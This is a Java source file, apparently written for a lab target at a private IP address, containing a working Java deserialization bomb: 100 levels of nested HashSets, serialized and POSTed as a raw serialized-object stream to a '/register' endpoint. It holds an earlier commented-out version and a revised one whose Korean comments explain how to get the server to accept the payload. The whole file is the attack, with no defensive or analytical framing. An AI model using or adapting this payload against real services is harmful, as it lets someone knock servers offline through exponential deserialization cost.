// import java.io.ByteArrayOutputStream;
// import java.io.IOException;
// import java.io.ObjectOutputStream;
// import java.io.OutputStream;
// import java.net.HttpURLConnection;
// import java.net.URL;
// import java.util.HashSet;
// import java.util.Set;

// public class InfPost {

//       static byte[] bomb() {
      
//         Set<Object> root = new HashSet<>();
//         Set<Object> s1 = root;
//         Set<Object> s2 = new HashSet<>();
      
//         for (int i = 0; i < 100; i++) {
//             Set<Object> t1 = new HashSet<>();
//             Set<Object> t2 = new HashSet<>();
//             t1.add("foo");
//             s1.add(t1);
//             s1.add(t2);
//             s2.add(t1);
//             s2.add(t2);
//             s1 = t1;
//             s2 = t2;
//         }

// 		ByteArrayOutputStream ba = new ByteArrayOutputStream();
//         try {
//             new ObjectOutputStream(ba).writeObject(root);
//         } catch (IOException e) {
//             throw new IllegalArgumentException(e);
//         }
//         return ba.toByteArray();
//     }

//   public static void main(String[] args) {
// 	try {
//         URL url = new URL("http://192.168.56.101:8080/register");
//         HttpURLConnection conn = (HttpURLConnection)url.openConnection();
//         conn.setRequestMethod("POST");
//         conn.setDoOutput(true);

//         conn.setRequestProperty("content-type", "multipart/form-data");

//         OutputStream out = conn.getOutputStream();
//         out.write(bomb());
        
//         int code = conn.getResponseCode();
//         if(code == 1){ code = 200; }
//         System.out.println("응답코드 : " + code);
        
//         out.close();
//         conn.disconnect();

// 	} catch (Exception e) {
// 		e.printStackTrace();
// 	}
// 	}
// }
  
import java.io.*;
import java.net.*;
import java.util.HashSet;
import java.util.Set;

public class InfPost {

    static byte[] bomb() {
        Set<Object> root = new HashSet<>(), s1 = root, s2 = new HashSet<>();
        for (int i = 0; i < 100; i++) {
            Set<Object> t1 = new HashSet<>(), t2 = new HashSet<>();
            t1.add("foo");
            s1.add(t1); s1.add(t2);
            s2.add(t1); s2.add(t2);
            s1 = t1; s2 = t2;
        }
        try (ByteArrayOutputStream ba = new ByteArrayOutputStream();
             ObjectOutputStream oos = new ObjectOutputStream(ba)) {
            oos.writeObject(root);
            oos.flush();
            return ba.toByteArray();
        } catch (IOException e) {
            throw new IllegalArgumentException(e);
        }
    }

    public static void main(String[] args) {
        try {
            URL url = new URL("http://192.168.56.101:8080/register"); // 그대로 사용
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setConnectTimeout(5000);
            conn.setReadTimeout(10000);

            // 핵심: multipart 아님! 직렬화 스트림 타입으로 보냄
            conn.setRequestProperty("Content-Type", "application/x-java-serialized-object");

            // 직렬화 바이트를 그대로 전송
            try (OutputStream out = conn.getOutputStream()) {
                out.write(bomb());
            }

            int code = conn.getResponseCode();
            System.out.println("응답코드 : " + code);

            // 에러 원인 보고 싶으면 본문 출력
            try (InputStream is = (code >= 400 ? conn.getErrorStream() : conn.getInputStream())) {
                if (is != null) {
                    try (BufferedReader br = new BufferedReader(new InputStreamReader(is))) {
                        String line; while ((line = br.readLine()) != null) System.out.println(line);
                    }
                }
            }
            conn.disconnect();
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}